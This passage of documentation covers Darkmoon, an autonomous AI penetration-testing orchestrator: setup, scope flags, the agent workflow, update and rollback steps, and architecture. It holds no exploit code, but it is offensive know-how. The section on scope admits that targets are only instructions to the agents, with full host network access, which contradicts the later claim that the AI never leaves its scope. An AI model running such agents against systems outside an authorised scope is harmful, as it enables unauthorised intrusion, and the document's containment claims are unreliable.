Running `install.sh` guarantees:

* a **clean Docker environment**
* **fresh image builds**
* **no leftover volumes or caches**
* a fully recreated **Darkmoon stack**

This prevents issues caused by stale caches or corrupted Docker layers.

---

##### When you do NOT need to run it

You typically **do not need to run `install.sh`** when modifying:

* agent Markdown files
* prompts
* workflows mounted through volumes

These changes are usually applied **live without rebuilding the stack**.

#### Using Docker compose

```bash
docker compose build
```

[Back to Summary](#summary)

### II.6.b Launching the stack

```bash
docker compose up -d
```

> [!NOTE]
> The first launch may take some time (image build).

[Back to Summary](#summary)



## II.7. Launch Darkmoon (User CLI)

A wrapper is provided : `darkmoon.sh`.

[Back to Summary](#summary)

### II.7.a Make the wrapper executable

```bash
chmod +x darkmoon.sh
```

[Back to Summary](#summary)

### II.7.b Install globally (optional)

```bash
sudo cp darkmoon.sh /usr/local/bin/darkmoon
```

[Back to Summary](#summary)

### II.7.c Launch Darkmoon with TUI Console

```bash
darkmoon
```

Or with a direct command :

```bash
darkmoon "TARGET: mydomain.com"
```

#### Pentest Agent — Scope definition

##### Quick Pentest (zero config)

```
TARGET: http://172.19.0.3:3000
```

That's it. Blackbox, all planes, no config needed.

##### Bug Bounty (flags activate it)

```
TARGET: http://172.19.0.3:3000 PROGRAM="Juice Shop" FOCUS=sqli,xss,idor,auth-bypass EXCLUDE=dom-xss,self-xss,clickjacking CREDS=user:user@juice-sh.op:user123,admin:admin@juice-sh.op:admin123 NOISE=moderate FORMAT=h1
```

Any flag after the URL switches to Bug Bounty mode automatically.

##### Flags Reference

| Flag | Description | Example |
|------|-------------|---------|
| `PROGRAM="name"` | Program name (report header; also the name of a new project, see [IV.8](#iv8-findings-reports-and-security-logging)) | `PROGRAM="Acme BB 2026"` |
| `TARGETS=a,b,...` | Additional in-scope assets | `TARGETS=*.acme.com,API:https://api.acme.com` |
| `OUT=a,b,...` | Out-of-scope (instruction to the agents, see below) | `OUT=payments.acme.com,10.0.0.0/8` |
| `EXCLUDE=a,b,...` | Attacks to skip (free-text, LLM interprets) | `EXCLUDE=dom-xss,clickjacking,CWE-352` |
| `FOCUS=a,b,...` | Attacks to prioritize (free-text, LLM interprets) | `FOCUS=sqli,rce,ssrf,idor` |
| `CREDS=r:u:p,...` | Test credentials (role:user:pass[@url]) | `CREDS=admin:admin@test.com:Pass1@http://t/login` |
| `TOKEN=t:v,...` | Pre-auth tokens (bearer, cookie, apikey) | `TOKEN=bearer:eyJhbG...@api.acme.com` |
| `NOISE=level` | Discovery aggressiveness | `stealth` / `low` / `moderate` |
| `SEVERITY=level` | Global max severity cap | `critical` / `high` / `medium` / `low` |
| `FORMAT=type` | Report output format | `standard` / `h1` / `bugcrowd` / `custom` |
| `RULES="r1;r2"` | Engagement rules (semicolon-separated) | `RULES="POC only;no real data"` |
| `SAFE_HARBOR=yn` | Safe harbor applies | `yes` / `no` |

**Scope is an instruction, not an isolation.** `TARGET`, `TARGETS=` and `OUT=` tell the agents what to test and what
to leave alone; the server does not check the destination of the commands it runs (`execute_command`), as in previous
releases. By default, as in production, the Toolbox has the host's full network access (`network_mode: host`, with
`NET_RAW` / `NET_ADMIN` and the Docker socket mounted) and Darkmoon does not limit destinations; exclusions and
`TARGET` are instructions to the agents. An operator who requires effective isolation must provide it himself
(dedicated host or VM, isolated network); a dedicated VM alone does not limit destinations: the restriction must be
enforced outside the environment Darkmoon controls (upstream firewall or network). Note that the mounted Docker socket and `NET_ADMIN` bypass an isolation
built inside Docker, and that changes to `docker-compose.yml` are overwritten by a reinstallation. What stays
enforced by the server: the tool whitelist, the blocked command patterns and the industrial refusals (OT / EV process ports), and
`darkmoon_ot_probe` only answers inside `DARKMOON_OT_LAB_SCOPE`.

##### EXCLUDE / FOCUS — Free-Form

Write whatever you want, the LLM understands it. No enum, no fixed list.

```
EXCLUDE=dom-xss,self-xss,clickjacking
EXCLUDE=H1
EXCLUDE=brute-force,rate-limiting,CWE-352
EXCLUDE=csrf on logout,info disclosure
```

```
FOCUS=sqli,rce,ssrf,idor
FOCUS=auth-bypass,jwt,deserialization
```

Only shortcut: `H1` = HackerOne Core Ineligible Findings.

##### Asset Types (optional prefix in TARGETS)

`DOMAIN`, `URL`, `API`, `CIDR`, `IP`, `IOS`, `ANDROID`, `SOURCE`, `EXEC`, `HW`

Prefix is optional — auto-detected if omitted.
Wildcards supported: `*.example.com`

##### Examples

**Minimal bounty:**
```
TARGET: http://172.19.0.3:3000 PROGRAM="Juice Shop" FOCUS=sqli,xss,idor
```

**Exclude specific attacks:**
```
TARGET: http://172.19.0.3:3000 FOCUS=sqli,rce,ssrf EXCLUDE=dom-xss,self-xss,clickjacking,open-redirect NOISE=moderate FORMAT=h1
```

**Multi-target with out-of-scope:**
```
TARGET: https://app.acme.com PROGRAM="Acme" TARGETS=*.acme.com,API:https://api.acme.com/v2 OUT=payments.acme.com,10.0.0.0/8 FOCUS=sqli,rce,ssrf EXCLUDE=H1 FORMAT=h1
```

**Full scope:**
```
TARGET: https://app.acme.com PROGRAM="Acme BB 2026" TARGETS=*.acme.com,API:https://api.acme.com/v2 OUT=payments.acme.com,10.0.0.0/8 FOCUS=sqli,rce,ssrf,idor,auth-bypass EXCLUDE=H1,dom-xss CREDS=user:h@test.com:Bug1!,admin:a@test.com:Adm1! NOISE=moderate FORMAT=h1 SEVERITY=critical SAFE_HARBOR=yes RULES="POC only;no real user data;24/7 window"
```

### II.7.d How to Use the Darkmoon Assessment Engine

#### Overview

Darkmoon operates as a **strategic vulnerability assessment orchestrator** rather than a traditional scanner.

Instead of executing a fixed sequence of tools, the system behaves like an **audit conductor** that:

1. Discovers the target environment
2. Models the attack surface
3. Classifies technology domains
4. Dispatches specialized assessment agents
5. Continuously adapts based on discovered signals
6. Produces a structured security report

This approach mirrors professional methodologies such as:

* ISO 27001
* NIST SP 800-115
* MITRE ATT&CK modeling
* Industrial audit practices

The orchestrator coordinates specialized sub-agents such as:

* PHP
* NodeJS
* Flask / Python
* ASP.NET
* GraphQL
* LLM / AI inference endpoints (OpenAI-compatible, Ollama, vLLM, TGI)
* Go
* Kubernetes
* Active Directory
* Ruby on Rails
* Spring Boot
* Headless Browser
* CMS engines (WordPress, Drupal, Joomla, Magento, PrestaShop, Moodle)

It also coordinates a set of **credential-gated** sub-agents for the cloud,
identity, CI/CD, IaC, secrets, data and infrastructure planes. These are dispatched
only on a **positive artifact** (a leaked credential, an exposed API/port, or scope
the operator supplied) — never on inference — the same manual-only discipline the
Active Directory and Kubernetes agents follow:

* Public cloud — `aws`, `azure`, `gcp`
* Microsoft identity — `entra-id`
* Source control & CI/CD — `github`, `gitlab`, `jenkins`
* Infrastructure as Code — `terraform`, `ansible`
* Containers & registries — `docker`, `container-registry`
* Secrets management — `hashicorp-vault`
* Databases & messaging/cache — `sql-databases`, `messaging-cache`

Each agent focuses on **a specific technology stack**.

---

### Step-by-Step Workflow

The Darkmoon assessment process follows a structured lifecycle.

### II.7.e Step 1 — Start an Assessment

The user begins by providing a **target host, domain, or IP address**.

Example:

```
TARGET: 172.20.0.4
```

<img src="pics/start-assesment.png" height="400">

This launches the assessment campaign.

The orchestrator immediately initializes a **session context**.

From the session logs we can see this initialization stage: 

```
darkmoon_get_session
→ session_id returned
```

The user receives a **monitoring command** to observe the assessment in real time:

```
./darkmoon.sh --log <session_id>
```

<img src="pics/log-command.png" height="200">

This allows the user to track the progress of the audit while it runs.

<img src="pics/log.png" height="500">

`./darkmoon.sh --log <session_id>` (or `darkmoon --log <session_id>`) opens a live console that prints every command
the agent runs on that session, with its output, as it runs. *Fixed 2026-11-22:* the console now listens on the
session's own stream (`/tmp/darkmoon_mcp_stream_<session_id>.sock`, where the MCP server broadcasts the commands of
that session) as well as the shared one; before, it ignored the session id and showed only
`darkmoon(live)> streaming MCP output...`. The session id must be letters, digits, `-` or `_` (64 characters at most).

It is a live stream, not a replay: only output produced while the console is open is shown. After 20 seconds without
any output it prints a hint: *no command output yet. This console shows commands while they run; if the session has
already ended, or its agent never ran a command (for example the model declined the task), there is nothing to
stream: see the web dashboard (Live output / run history).* (The web dashboard is part of Darkmoon Pro; in
Community, the agent's transcript is the console session itself.) `Ctrl+C` quits.


---

### II.7.f Step 2 — Environmental Discovery

Once the session begins, the system performs **controlled reconnaissance**.

The goal is not exploitation but **environment understanding**.

Activities include:

* Port scanning
* Protocol detection
* HTTP service discovery
* Banner analysis
* Basic service fingerprinting

Example from the session log: 

```
workflow: port_scan
target: 172.20.0.4
ports discovered: 80
```

At this stage the system answers questions such as:

* Which ports are exposed?
* Which protocols are running?
* Is the target a web application, network service, or identity service?

This phase builds the **initial attack surface model**.

<img src="pics/enumeration.png" height="400">

---

### II.7.g Step 3 — Technology Fingerprinting

Once exposed services are identified, Darkmoon determines the **technology stack**.

Typical signals collected include:

* HTTP headers
* Server banners
* Framework fingerprints
* CMS signatures
* API endpoints
* JavaScript frameworks

Example signals observed in the session: 

```
Server: Apache/2.4.38
X-Powered-By: PHP/7.1.33
WordPress detected
plugins detected
```

At this stage the orchestrator builds a **technology profile** such as:

```
Web Application
 ├── Apache
 ├── PHP
 └── WordPress CMS
```

This classification is critical because it determines **which specialized agents must be executed**.

<img src="pics/matrix.png" height="400">

---

### II.7.h Step 4 — Attack Surface Modeling

The system then constructs an internal representation of the target environment.

The model includes:

* exposed endpoints
* authentication surfaces
* APIs
* frameworks
* infrastructure components

Example elements discovered in the session: 

```
/wp-json/  → REST API
/xmlrpc.php → remote publishing interface
/wp-login.php → authentication endpoint
```

This information defines the **attack surface map** used by the orchestrator.

---

### II.7.i Step 5 — Sub-Agent Selection

Once the environment is understood, the orchestrator dynamically selects **specialized agents**.

The selection is based on detected technology signals.

Examples:

| Signal detected    | Agent triggered |
| ------------------ | --------------- |
| WordPress          | wordpress       |
| GraphQL endpoint   | graphql         |
| LLM / AI endpoint  | llm             |
| NodeJS / Express   | nodejs          |
| Flask / Django     | flask           |
| ASP.NET            | aspnet          |
| Java Spring        | springboot      |
| Ruby               | ruby            |
| Active Directory   | ad              |
| Kubernetes cluster | kubernetes      |

Multiple agents may run **in parallel** if several technologies are detected.

This prevents the tool from missing vulnerabilities across **hybrid architectures**.

---

### II.7.j Step 6 — Reactive Multi-Agent Execution

The orchestrator uses a **reactive feedback loop**.

After each agent finishes:

1. The results are analyzed.
2. Newly discovered technologies are evaluated.
3. Additional agents may be dispatched.

Example logic:

```
Initial scan
   ↓
WordPress detected
   ↓
WordPress agent executed
   ↓
Plugin exposes GraphQL API
   ↓
GraphQL agent triggered
```

This allows the system to **adapt dynamically** to the architecture discovered during the audit.

<img src="pics/sub-agent.png" height="150">

---

### II.7.k Step 7 — Evidence-Based Findings

The system follows strict validation rules.

A vulnerability is reported only when **evidence exists**, such as:

* HTTP request used
* payload sent
* raw response received
* extracted data or proof of execution

If proof is incomplete, the finding is labeled:

```
UNCONFIRMED SIGNAL
```

This ensures the report remains **audit-grade** and defensible.

<img src="pics/report.png" height="400">

---

### II.7.l Step 8 — Campaign Completion

The assessment ends when:

* no new technology signals appear
* all relevant agents have executed
* attack surface coverage is sufficient

The orchestrator then triggers the **reporting phase**.

The final report summarizes:

* discovered technologies
* attack surfaces
* validated vulnerabilities
* supporting evidence
* risk classification

---

### II.7.m High-Level Workflow Diagram

```
                +--------------------+
                |   User provides    |
                |   target address   |
                +----------+---------+
                           |
                           v
               +----------------------+
               | Session Initialization|
               | darkmoon_get_session |
               +----------+-----------+
                          |
                          v
               +----------------------+
               | Environmental        |
               | Discovery            |
               | (ports, services)    |
               +----------+-----------+
                          |
                          v
               +----------------------+
               | Technology           |
               | Fingerprinting       |
               +----------+-----------+
                          |
                          v
               +----------------------+
               | Attack Surface       |
               | Modeling             |
               +----------+-----------+
                          |
                          v
               +----------------------+
               | Sub-Agent Selection  |
               +----------+-----------+
                          |
                          v
              +-----------------------+
              | Multi-Agent Execution |
              | Reactive Loop         |
              +----------+------------+
                         |
                         v
              +-----------------------+
              | Evidence Validation   |
              +----------+------------+
                         |
                         v
              +-----------------------+
              | Final Security Report |
              +-----------------------+
```

### II.7.n What the User Needs to Do

From the user's perspective the workflow is extremely simple.

#### 1️⃣ Provide a target

```
TARGET: <ip or domain>
```

#### 2️⃣ Monitor the session

```
./darkmoon.sh --log <session_id>
```

#### 3️⃣ Wait for the assessment to complete

The orchestrator automatically:

* discovers technologies
* dispatches agents
* collects evidence
* generates the report

No manual tool selection is required.

---

### II.7.o Key Advantages of the Workflow

Compared to traditional scanners, Darkmoon:

✔ models the system before testing
✔ adapts to discovered technologies
✔ coordinates multiple specialized engines
✔ avoids noisy scanning
✔ produces evidence-driven findings

This makes it suitable for **industrial-grade security assessments**.

## II.8. Direct access to the container (debug)

It is possible to enter the OpenCode container directly :

```bash
docker exec -ti opencode bash
```

This allows :

- to inspect files,
- to modify agents,
- to test OpenCode directly.

[Back to Summary](#summary)

## II.9. Where to modify what (summary)

| Action                    | Where                             |
| ------------------------- | --------------------------------- |
| Change the LLM model      | `.env`                            |
| Modify `opencode.json`    | `darkmoon-settings/opencode.json` |
| Modify `auth.json`        | `darkmoon-settings/auth.json`     |
| Add or customise an agent | `darkmoon-settings/agents/` (overlay on the shipped agents) |
| Add an agent before build | `conf/agents/`                    |

[Back to Summary](#summary)

## II.10. Quick summary

- `.env` → AI configuration
- `docker compose up -d` → launch
- `darkmoon` → usage
- Volumes → persistence & live modification

[Back to Summary](#summary)

## II.11. Clipboard & Terminal (OSC 52)

Darkmoon's interactive console (the **TUI**) runs **inside a container**, so it cannot reach your host clipboard directly. Every copy action — text selection, and **Ctrl+P → "Copy session transcript"** / **"Copy last assistant message"** — sends the data to your machine through the **OSC 52** terminal escape sequence. Your **terminal emulator must support (and allow) OSC 52 clipboard writes**, otherwise the copy silently goes nowhere.

> ⚠️ The **"Copied to clipboard"** message is shown as soon as the sequence is emitted — it does **not** guarantee your terminal accepted it. If pasting yields nothing, the cause is almost always terminal-side, not Darkmoon.

### Symptom

- "Copied to clipboard" appears, but `Ctrl+V` (or `Ctrl+Shift+V`) pastes nothing — neither inside the TUI nor in any other application.
- Most common on **GNOME Terminal / VTE** (the Ubuntu default), which does not honor OSC 52 clipboard writes by default.

### Confirm it is your terminal

Run this **outside** Darkmoon, then try to paste somewhere:

```bash
printf '\033]52;c;%s\007' "$(printf 'osc52-test' | base64)"
```

If pasting does **not** give you `osc52-test`, your terminal is dropping OSC 52.

### Fixes

| Situation | Fix |
|-----------|-----|
| Terminal without OSC 52 (GNOME Terminal, older Konsole/PuTTY) | Use an OSC 52‑capable terminal: **kitty**, **WezTerm**, **Alacritty**, **foot**, **xterm** (`allowWindowOps` / `52` not blocked), **Windows Terminal**, or **iTerm2** (enable *Allow clipboard access*) |
| Inside **tmux / screen** | tmux: add `set -g set-clipboard on` (Darkmoon already wraps the sequence for tmux passthrough). screen: enable clipboard or use a compatible terminal |
| Over **SSH** | Works as long as the **local** terminal supports OSC 52 — nothing to install on the server |
| Very large **session transcript** | OSC 52 has per‑terminal size limits and may be truncated even on a supported terminal. For full output, use the report files in **`./reports`** |

> 💡 Darkmoon cannot work around this from inside the container: for a containerized TUI, OSC 52 is the only portable bridge to the host clipboard. Clipboard behaviour therefore depends entirely on your terminal configuration.

[Back to Summary](#summary)

## II.12. Updating, resuming a session and rolling back

Every command below runs on the host, from the install folder (the one holding `docker-compose.yml`). An update
changes the images and the repository files; your data (`darkmoon-settings`, `reports`, `sessions`, `workflows`) stays
in place. `./install.sh` is **not** the way to update: it rebuilds the install from scratch
([II.6.a](#ii6a-building-the-images)).

### II.12.a Before an update

1. **Finish or close the campaigns still open.** List them:

   ```bash
   grep -l '"status": "running"' darkmoon-settings/campaigns/*.json
   ```

   For each one, either let the mission end (the orchestrator finalises the campaign and writes its report), or close
   it without the model, with the image in service (status `aborted`, report written from the findings already
   stored; nothing is deleted):

   ```bash
   docker compose exec -T opencode bash -lc 'cd /opt/darkmoon/mcp/server && . .venv/bin/activate && python -c "import sys; from api.live_push import abort_campaign; print(abort_campaign(sys.argv[1], executive_summary=\"Closed before the update\"))" "$1"' bash <campaign_id>
   ```

   `<campaign_id>` is the file name listed above without `.json`. Run the `grep` again: it must list nothing.
   Why: after the update, a campaign opened by the previous version is continued only when OpenCode's session store
   proves which session opened it (see [II.12.c](#ii12c-resuming-a-session--s)). Otherwise the resumed session opens a
   new campaign and the old one stays `running`, with all its data.

2. **Record the images in service and keep a copy of them.** `docker compose up -d` pulls `latest` again, and no
   registry tag is guaranteed to exist for a given commit of this repository: the reference of the image you run
   today is its digest, read on your own host.

   ```bash
   for c in opencode darkmoon; do
     id=$(docker inspect --format '{{.Image}}' "$c")
     echo "$c $id $(docker image inspect --format '{{join .RepoDigests " "}}' "$id")"
     docker tag "$id" "darkmoon-rollback/$c:before-update"
   done | tee "images-before-update-$(date +%Y%m%d-%H%M%S).txt"
   git rev-parse HEAD
   ```

   Each line gives the container, the image id and its registry reference `ascit/<image>@sha256:<digest>` (empty for
   an image built locally, for example with `docker-compose-dev.yml`). The `darkmoon-rollback/...:before-update`
   tags keep both images on the host after the update; remove them with `docker rmi` once you no longer need a
   rollback.

3. **Back up the data**, with the stack stopped (`./workflows` and `darkmoon-settings/.locks` belong to root, hence
   `sudo`):

   ```bash
   docker compose stop
   sudo tar -czf "darkmoon-backup-$(date +%Y%m%d-%H%M%S).tgz" darkmoon-settings reports sessions workflows .opencode.env docker-compose.yml
   ```

### II.12.b Updating

```bash
git pull
docker compose up -d
docker logs opencode 2>&1 | grep -E 'FATAL|WARNING|NOTICE'
```

`docker compose up -d` pulls the new images (`pull_policy: always`) and recreates the containers on the same folders.
At the first start of a new version, the start log reports what it did with your files:

- `./workflows`: shipped workflows missing from the folder are added (`Workflow added from image: ...`); an engine
  file (`list_workflows.py`, `base.py`, `__init__.py`) that differs from the image is replaced, the previous copy being
  kept as `<name>.bak-<date>` (`NOTICE: workflow engine file ...`); your own workflows are never touched.
- `darkmoon-settings/agents`: see *Upgrading an install from before the overlay* in
  [V.6.b](#v6b-after-build-your-agents-in-darkmoon-settingsagents-overlay).
- a `darkmoon-settings/opencode.jsonc` of yours is still applied; the start log says it overrides `opencode.json`.

### II.12.c Resuming a session (`-s`)

When you leave the TUI, OpenCode prints `Continue  opencode -s <session_id>`: that command runs inside the
container. From the host, use the launcher with the same id:

```bash
./darkmoon.sh -s <session_id>                      # reopen the session in the TUI
./darkmoon.sh "continue the assessment" -s <session_id>   # one-shot: the message comes FIRST
docker compose exec opencode opencode session list -n 20  # recent sessions: id, title, last update
```

`--log <session_id>` is a different id: the short MCP session id the agent gives for the live console, not the
`ses_...` id that `-s` takes.

Which session belongs to a campaign:

- a campaign opened by this version records it: `grep '"root_session_id"' darkmoon-settings/campaigns/<campaign_id>.json`;
- a campaign opened by an earlier version does not (its `session_id` field is not an OpenCode session id). Find the
  session whose tools returned or named the campaign id in OpenCode's store:

  ```bash
  docker compose exec -T opencode opencode db "WITH RECURSIVE hit(id) AS (SELECT DISTINCT session_id FROM part WHERE data LIKE '%<campaign_id>%'), up(id, parent_id) AS (SELECT s.id, s.parent_id FROM session s JOIN hit ON s.id = hit.id UNION SELECT s.id, s.parent_id FROM session s JOIN up ON s.id = up.parent_id) SELECT id, title, datetime(time_updated / 1000, 'unixepoch') AS updated FROM session WHERE id IN (SELECT id FROM up) AND parent_id IS NULL"
  ```

  One line: that is the session to resume. Several lines: the earlier version gave the same campaign id to several sessions
  (several missions the same day without a container restart); no session can continue it, close it as in
  [II.12.a](#ii12a-before-an-update).

What a resumed session does: it continues its own campaign while that campaign is open; a finished campaign
(`completed`, `aborted`, `stopped`) is never reopened, the resumed session opens a new campaign for the rest. After an
update, a campaign opened by the previous version is continued only when the store proves it belongs to the resumed
session (a campaign initialisation of that session returned exactly its id, and no other session names it); otherwise
a new campaign is opened and the old one stays `running`.

### II.12.d Rolling back to the previous images

1. Under the version you leave, finish or close the open campaigns ([II.12.a](#ii12a-before-an-update), step 1): a
   campaign opened or continued by this version is bound to its run; the previous version does not continue it (it
   stays readable, with the status it had).
2. Stop the stack and put `./workflows` back as the previous image expects it (this version added four typed
   workflows and may have replaced the engine; `sudo` because the folder belongs to root):

   ```bash
   docker compose down
   sudo cp -a workflows "workflows.pre-rollback-$(date +%Y%m%d-%H%M%S)"
   cd workflows
   sudo mkdir -p .pre-rollback
   for f in ado_audit.py ot_assess.py ot_assess_scope.py ot_probe.py; do [ -e "$f" ] && sudo mv "$f" .pre-rollback/; done
   ls list_workflows.py.bak-*      # the OLDEST copy is the engine of the version you go back to
   sudo mv list_workflows.py .pre-rollback/ && sudo cp -a list_workflows.py.bak-<oldest date> list_workflows.py
   sudo rm -rf __pycache__
   cd ..
   ```

   Without any `list_workflows.py.bak-*`, take the engine from the previous image instead:
   `docker run --rm --entrypoint cat <previous image> /opt/darkmoon/default-workflows/list_workflows.py | sudo tee workflows/list_workflows.py >/dev/null`.
   One of the four files that you modified, or a file of yours with the same name, stays in `workflows/.pre-rollback/`
   and in the copy: put it back by hand. Never empty `./workflows` (your workflows are in it).
3. Pin the previous images in `docker-compose.yml`, with the references recorded before the update:

   ```yaml
     darkmoon:
       image: ascit/darkmoon@sha256:<digest recorded for darkmoon>   # or darkmoon-rollback/darkmoon:before-update
       pull_policy: missing
     opencode:
       image: ascit/opencode-darkmoon@sha256:<digest recorded for opencode>   # or darkmoon-rollback/opencode:before-update
       pull_policy: missing
   ```

   `pull_policy: missing` uses the copy kept on the host and pulls the digest only if it is absent; with
   `pull_policy: always`, a `darkmoon-rollback/...` tag cannot be pulled and the start fails.
4. Start and check:

   ```bash
   docker compose up -d
   docker inspect --format '{{.Config.Image}} {{.Image}}' opencode darkmoon
   ```

   The image ids must be those recorded before the update. The launcher of the newer version works with the previous
   image; nothing else to change. Data, reports and agents are read as they are.

After the rollback, resuming (`-s`) the session of a campaign finished under the newer version opens a new campaign.

To update again later, restore the file first (`git checkout -- docker-compose.yml`), then follow
[II.12.a](#ii12a-before-an-update) and [II.12.b](#ii12b-updating).

[Back to Summary](#summary)

# III. Uses

## III.1. Prompt Examples

Here's a list of example prompts you can use with Darkmoon:

### DVGA (Damn Vulnerable GraphQL Application)

```
TARGET:  http://localhost:5013
```

### Juice Shop (with browser / headless)

```
TARGET:  http://localhost:3000
```

### Juice Shop (API only / headless-free)

```
TARGET:  http://localhost:3000
```

[Back to Summary](#summary)

# IV. Architecture

This document explains how Darkmoon is built, who is responsible for what, and why the architecture is robust. It avoids unnecessary low-level details while remaining technically clear.

**Target audience:** security professionals, developers, DevSecOps engineers, technical reviewers, and advanced contributors.

[Back to Summary](#summary)

## IV.1. Core Idea

Darkmoon is built around a strict and deliberate principle:

> [!NOTE]
> The AI never interacts directly with pentesting tools.

The AI is responsible for reasoning, planning, and decision-making, but it does not execute anything itself. Every concrete action goes through a controlled intermediary layer. This design significantly increases security, improves operational control, and prevents unpredictable behavior from the AI.

[Back to Summary](#summary)

## IV.2. Main Components (Who Does What)

### IV.2.a. OpenCode — The Brain

OpenCode acts as the central orchestrator of the system. It communicates with the LLM, manages AI agents, determines the next actions to perform, and calls the MCP whenever a real-world action is required. Importantly, OpenCode never executes any pentesting tool directly. It strictly remains at the orchestration and reasoning level.

[Back to Summary](#summary)

### IV.2.b. AI Agents — The Strategy Layer

AI agents are defined in Markdown files. Their purpose is to describe the pentesting methodology and enforce structured execution phases such as reconnaissance, scanning, exploitation, validation, and reporting.

Because they are written in Markdown, agents are readable, auditable, and version-controlled through Git. They can be modified without rebuilding the entire project. This design ensures transparency and flexibility while maintaining strict behavioral constraints such as autonomy and non-interactivity.

[Back to Summary](#summary)

### IV.2.c. MCP Darkmoon — The Security Gatekeeper

The MCP is the central security boundary of Darkmoon. It exposes only explicitly authorized functions to the AI and executes actions on its behalf. All inputs and outputs are strictly controlled and structured.

This means the AI can only perform operations that the MCP explicitly allows. The MCP effectively acts as an internal controlled API layer, ensuring that the AI never gains direct access to the system or execution environment.

[Back to Summary](#summary)

### IV.2.d. Darkmoon Toolbox — The Real Tools

The Toolbox contains the actual pentesting tools and runs inside a dedicated Docker container. Its purpose is to guarantee isolation, reproducibility, and environmental consistency.

Tools are compiled once and executed within a minimal runtime environment. This reduces dependencies, minimizes the attack surface, and ensures stable behavior across deployments.

[Back to Summary](#summary)

### IV.2.e. Docker & Volumes — Isolation and Persistence

Docker is used to isolate system components from each other and from the host system. This reduces risk exposure and enforces strict runtime boundaries. Volumes allow configuration and data to persist while still enabling dynamic modifications without requiring full redeployment.

[Back to Summary](#summary)

## IV.3. Execution Flow (Simple Overview)

When a user submits a prompt, OpenCode analyzes the request and delegates the mission to an AI agent. The agent determines the appropriate strategy and, when an action is needed, calls a function exposed by the MCP. The MCP then executes the corresponding tool inside the Docker-based Toolbox. Results are returned to the MCP, passed back to the agent in structured form, and used to determine the next step or produce a final report. The entire flow remains controlled and traceable.

[Back to Summary](#summary)

### IV.3.a Deployment diagram

This diagram illustrates the overall architecture and data flow of the system. The User interacts with the platform through a command-line interface or prompt sent to DarkmoonCLI. This interface forwards the request to OpenCode, which acts as the orchestration layer responsible for managing AI-driven tasks.

OpenCode communicates with MCP (Model Context Protocol) to access external capabilities.

MCP then interacts with the Toolbox, a collection of tools executed through the Docker API, allowing isolated and reproducible execution environments. This layered architecture separates the user interface, AI orchestration, tool abstraction, and actual execution of security tools.

```mermaid
flowchart LR
  User -->|CLI / Prompt| DarkmoonCLI
  DarkmoonCLI --> OpenCode
  OpenCode --> MCP
  MCP -->|Docker API| Toolbox
```

[Back to Summary](#summary)

### IV.3.b Network flow diagram

This sequence diagram describes the step-by-step interaction between the user, the AI system, and the execution environment. The process begins when the User submits a prompt to OpenCode. OpenCode delegates the task to an AI Agent, which determines the appropriate actions to perform. The agent calls a function exposed through MCP Darkmoon, which serves as a standardized interface to external tools.

MCP then triggers the execution of a real tool inside the Docker Toolbox. Once the tool finishes its execution, the results are returned to MCP, which formats them into a structured output.

The AI agent analyzes these results to decide the next action or produce a conclusion. Finally, OpenCode delivers a summarized result back to the user.

```mermaid
sequenceDiagram
  participant U as User
  participant O as OpenCode
  participant A as AI Agent
  participant M as MCP Darkmoon
  participant T as Docker Toolbox

  U->>O: User prompt
  O->>A: Delegate task
  A->>M: MCP function call
  M->>T: Execute real tool
  T-->>M: Results
  M-->>A: Structured output
  A-->>O: Next decision
  O-->>U: Summary / result
```

[Back to Summary](#summary)

### IV.3.c Activity diagram — End-to-end penetration testing

This diagram represents the logical workflow followed by the AI agent during an automated security testing process. The workflow starts when a user prompt triggers the AI Agent, which initiates a reconnaissance phase to gather information about the target system. The process then moves to automated scanning, where vulnerabilities are searched using automated tools.

If potential weaknesses are discovered, the agent attempts targeted exploitation to verify their existence. The impact validation phase confirms whether the exploitation leads to a meaningful security impact. If further exploration is required, the workflow loops back to the scanning phase for deeper analysis.

Once sufficient findings are collected, the system performs correlation and reporting, producing a structured report before reaching the final step of the process.

```mermaid
flowchart TD
  Start([User Prompt])
  Agent[AI Agent]
  Recon[Reconnaissance]
  Scan[Automated Scanning]
  Exploit[Targeted Exploitation]
  Validate[Impact Validation]
  Report[Correlation & Reporting]
  End([End])

  Start --> Agent
  Agent --> Recon
  Recon --> Scan
  Scan --> Exploit
  Exploit --> Validate
  Validate --> Scan
  Validate --> Report
  Report --> End
```

[Back to Summary](#summary)

## IV.4. Security by Design

Darkmoon enforces clear boundaries:

| From    | To      | Role             |
| ------- | ------- | ---------------- |
| Agent   | MCP     | Action control   |
| MCP     | Toolbox | Secure execution |
| Toolbox | Host    | Docker isolation |

The AI does:

- Never executes system commands
- Never controls Docker
- Never leaves its designated scope

[Back to Summary](#summary)

## IV.5. Why This Architecture Is Robust

The architecture is robust because responsibilities are clearly separated and there is no hidden or implicit logic. Each layer has a single, well-defined role and communicates through explicit interfaces. Components can be replaced independently without breaking the overall system. The platform is not locked to any specific AI provider and is suitable for sensitive or controlled environments where predictability and auditability are essential.

> [!NOTE]
> For a deeper understanding of how agents operate, see [AI Agents](#v-ai-agents).

[Back to Summary](#summary)

## IV.6. Current architecture and data flow

State of the `master` branch on 2026-11-20 (Darkmoon Community, after the executive-security release). Everything
below runs on your machine; nothing is sent to Darkmoon.

```mermaid
flowchart LR
  OP["Operator"] -->|"darkmoon CLI / console"| OC["OpenCode console<br/>pentest orchestrator + 50 specialists"]
  OC -->|"each message, before the model<br/>conf/plugins/darkmoon-privacy.ts"| PS["prompt tokenizer<br/>(local socket of the MCP)"]
  OC -->|"MCP over stdio, 13 tools"| MCP["MCP server<br/>mcp/src/server.py"]
  PS --- PG
  MCP --> PG["Privacy gateway<br/>vault + command gateway<br/>mcp/src/privacy/"]
  PG -->|"docker exec, allow-listed tools"| TB["Toolbox container<br/>darkmoon"]
  MCP -->|"dashboard_* writes"| ST[("Local JSON store<br/>~/.local/share/opencode")]
  ST --> EC["exec_core<br/>Cyber Score, plan, frameworks,<br/>profile, report model"]
  ST --> AP["Attack-path engine<br/>declared + inferred, never proven"]
  EC --> RP["Markdown report<br/>darkmoon-report/v2"]
  AP --> RP
  ST --> TE["Terminal Explorer<br/>/explore, read-only, no model call"]
  EC --> TE
  AP --> TE
```

| Layer | Code | Role |
|---|---|---|
| Console and agents | Darkmoon fork of OpenCode; `conf/agents/*.md` (51 files: `pentest` + 50 specialists) | Reasoning, planning, dispatch of specialists |
| Privacy | `conf/plugins/darkmoon-privacy.ts`, `mcp/src/privacy/`, `mcp/src/prompt_socket.py` | Placeholders instead of real values, both in the prompt and in tool calls and outputs ([I.a](#ia-privacy-gateway--reversible-local-tokenization)) |
| MCP server | `mcp/src/server.py` | The only way for the model to act ([IV.7](#iv7-mcp-tools-13)) |
